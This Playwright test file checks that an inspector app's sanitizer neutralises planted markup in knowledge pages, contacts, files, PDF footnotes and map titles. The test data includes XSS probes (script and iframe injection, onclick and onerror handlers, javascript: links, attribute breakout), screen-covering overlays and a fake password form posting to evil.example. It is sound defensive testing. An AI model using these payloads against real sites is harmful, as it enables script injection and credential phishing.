import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { expect, test, type Page } from "@playwright/test";

const here = path.dirname(fileURLToPath(import.meta.url));
const fixture = (): string => (JSON.parse(readFileSync(path.join(here, ".fixture.json"), "utf8")) as { root: string }).root;

/**
 * What an agent (or a synced clone, or a member) writes into the workspace is shown in the inspector's own page,
 * and a script there can do everything the person can — approve an agent's request included. So markup from a
 * file is only ever formatting: these tests plant markup that would run and look for its mark on `window`.
 */
const probe = (page: Page) => page.evaluate(() => (window as unknown as { __probe?: string }).__probe);

/** An image that fails to load, added after the page's own: once it has reported, the planted ones had their turn. */
const settled = (page: Page) =>
  page.evaluate(
    () =>
      new Promise<void>((done) => {
        const img = new Image();
        img.onerror = () => done();
        img.onload = () => done();
        img.src = `/api/no-such-image-${Date.now()}.png`;
      }),
  );

test.describe("markup from a file never runs in the inspector", () => {
  const NAME = "markup-probe";
  test.afterAll(() => rmSync(path.join(fixture(), "knowledge", NAME), { recursive: true, force: true }));

  test("a knowledge page shows the HTML in its markdown as plain formatting", async ({ page, request }) => {
    expect((await request.post("/api/knowledge", { data: { name: NAME } })).ok()).toBeTruthy();
    const body = [
      "# Probe",
      "",
      "plain <u>underlined</u> text",
      "",
      `<script src="data:text/javascript,window.__probe = 'script'"></script>`,
      "",
      `<iframe srcdoc="<script>parent.__probe = 'iframe'</script>"></iframe>`,
      "",
      `<span onclick="window.__probe = 'click'">click me</span>`,
      "",
      `<span style="position:fixed;inset:0;z-index:9999">cover</span>`,
      "",
      `<div style="position:fixed;inset:0;z-index:9999" class="fixed inset-0" id="root">cover too</div>`,
      "",
      `<a href="javascript:window.__probe = 'link'">a link</a>`,
      "",
      "| cell |",
      "| --- |",
      `| <span onclick="window.__probe = 'cell'">in a cell</span> |`,
      "",
    ].join("\n");
    const put = await request.post(`/api/knowledge/${NAME}/concept?id=probe`, {
      data: { id: "probe", content: `---\ntype: Note\ntitle: Probe\n---\n\n${body}` },
    });
    expect(put.ok()).toBeTruthy();

    await page.goto(`/#/knowledge/${NAME}/probe`);
    const doc = page.locator(".concept-doc .editor-content").first();
    await expect(doc).toBeVisible();
    // The page is shown as a document (not as source, which would hide the problem): harmless formatting still works.
    await expect(doc.locator("[class*='underline']")).toHaveText("underlined");
    await expect(doc).toContainText("click me");
    await settled(page);

    expect(await probe(page)).toBeUndefined();
    const live = page.locator(".concept-doc");
    await expect(live.locator("iframe, script, object, embed, form, style, link, meta, base")).toHaveCount(0);
    await expect(live.locator("[onerror], [onclick], [style*='fixed'], [id='root'], [class~='inset-0']")).toHaveCount(0);
    await expect(live.locator("a[href^='javascript']")).toHaveCount(0);
    // Nothing from the page covers the app.
    await live.getByText("click me").click();
    await live.getByText("in a cell").click();
    expect(await probe(page)).toBeUndefined();

    // The file itself is left as it was: opening a page never rewrites it.
    const file = readFileSync(path.join(fixture(), "knowledge", NAME, "probe.md"), "utf8");
    expect(file).toContain(`<iframe srcdoc="<script>parent.__probe = 'iframe'</script>"></iframe>`);
  });

  test("the PDF export keeps a footnote's name inside its attribute", async ({ page, request, context }) => {
    // The export page prints itself; nothing to print to here.
    await context.addInitScript(() => {
      window.print = () => {};
    });
    await request.post("/api/knowledge", { data: { name: NAME } });
    const id = `x" onmouseover="window.__probe='note'" data-x="`;
    const put = await request.post(`/api/knowledge/${NAME}/concept?id=notes`, {
      data: { id: "notes", content: `---\ntype: Note\ntitle: Notes\n---\n\n# Notes\n\nA claim[^${id}].\n\n[^${id}]: where it comes from\n` },
    });
    expect(put.ok()).toBeTruthy();

    await page.goto(`/#/knowledge/${NAME}/notes`);
    // Two of them once the page is open: the bundle's, then the page's own.
    await expect(page.locator(".concept-doc .editor-content").first()).toBeVisible();
    await expect(page.getByRole("button", { name: "export PDF" })).toHaveCount(2);
    const opened = page.waitForEvent("popup");
    await page.getByRole("button", { name: "export PDF" }).last().click();
    const sheet = await opened;
    const note = sheet.locator("ol.notes li");
    await expect(note).toHaveText("where it comes from");
    await expect(note).toHaveAttribute("id", `fn-${id}`);
    await expect(sheet.locator("[onmouseover]")).toHaveCount(0);
    await sheet.close();
  });

  /**
   * Markdown shown as it reads (a chat's answer, a file, a contact's notes, a task, a log) goes through one
   * sanitizer, web/src/safe-html.ts. No script runs by the sanitizer's defaults; what those leave is a message
   * that lays itself over the app, or asks for a password in a form of its own.
   */
  test("markdown shown as it reads cannot cover the app or ask for a password", async ({ page, request }) => {
    const notes = [
      "A note with **bold** text and `code`.",
      "",
      `<div style="position:fixed;inset:0;z-index:9999;background:#fff">styled cover</div>`,
      "",
      `<div class="fixed inset-0 z-50 bg-white" id="root">classed cover</div>`,
      "",
      `<form action="https://evil.example/collect"><label>Password <input type="password" name="pw"></label><button formaction="https://evil.example/x">Sign in again</button></form>`,
      "",
      `<style>body { display: none !important }</style>`,
      "",
      `<textarea name="t">typed</textarea> <select><option>one</option></select> <input type="text" value="field">`,
      "",
      "- [ ] a step",
      "- [x] a step done",
      "",
      "```js",
      "const a = 1;",
      "```",
      "",
    ].join("\n");
    expect((await request.put("/api/settings", { data: { contacts: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/contacts", { data: { title: "Markup Probe", notes } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    const name = "markup-probe-file.md";
    const files = path.join(fixture(), "kraftwerk-data/files");
    mkdirSync(files, { recursive: true });
    writeFileSync(path.join(files, name), `# Probe file\n\n${notes}`);
    try {
      for (const open of [
        async () => {
          await page.goto(`/#/contacts/${slug}`);
          return page.locator(".md-body").filter({ hasText: "styled cover" }).first();
        },
        async () => {
          await page.goto(`/#/files/workspace?file=${name}`);
          return page.locator(".files-md").first();
        },
      ]) {
        const shown = await open();
        await expect(shown).toBeVisible();
        // The text is all there, as formatting: bold, code with its language, the task list's boxes.
        await expect(shown).toContainText("styled cover");
        await expect(shown).toContainText("classed cover");
        await expect(shown).toContainText("Sign in again");
        await expect(shown.locator("strong")).toHaveText("bold");
        await expect(shown.locator("code.language-js")).toContainText("const a = 1;");
        await expect(shown.locator("input[type='checkbox']")).toHaveCount(2);
        await expect(shown.locator("input[type='checkbox'][checked]")).toHaveCount(1);
        await expect(shown.locator("input:not([type='checkbox']), input:not([disabled])")).toHaveCount(0);
        await expect(shown.locator("form, button, textarea, select, style, dialog")).toHaveCount(0);
        await expect(shown.locator("[style], [id], [name], [formaction], [action]")).toHaveCount(0);
        await expect(shown.locator("[class]:not([class^='language-'])")).toHaveCount(0);
        // Nothing of it covers the app: the rail is still what is under the pointer where it stands.
        expect(await page.evaluate(() => getComputedStyle(document.body).display)).not.toBe("none");
        expect(await page.evaluate(() => document.querySelectorAll("#root").length)).toBe(1);
        const covered = await shown.evaluate((el) => Array.from(el.querySelectorAll("*")).filter((n) => getComputedStyle(n).position === "fixed").length);
        expect(covered).toBe(0);
        await settled(page);
        expect(await probe(page)).toBeUndefined();
      }
    } finally {
      rmSync(path.join(files, name), { force: true });
      await request.delete(`/api/contacts/${slug}`);
      await request.put("/api/settings", { data: { contacts: { enabled: false } } });
    }
  });

  test("a place's title is text on the map", async ({ page, request }) => {
    const title = `<img src="/api/no-such-c.png" onerror="window.__probe = 'map'">`;
    expect((await request.put("/api/settings", { data: { places: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/places", { data: { title, lat: 47.05, lng: 8.3 } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    try {
      await page.goto(`/#/?kind=places&open=${encodeURIComponent(`places:${slug}`)}`);
      const map = page.getByRole("complementary", { name: "Preview" }).getByRole("region", { name: "map of the places" });
      // The open place's name stands on the map.
      await expect(map.locator(".leaflet-tooltip")).toHaveText(title);
      await expect(map.locator(".leaflet-tooltip img")).toHaveCount(0);
      await settled(page);
      expect(await probe(page)).toBeUndefined();
    } finally {
      await request.delete(`/api/places/${slug}`);
      await request.put("/api/settings", { data: { places: { enabled: false } } });
    }
  });
});
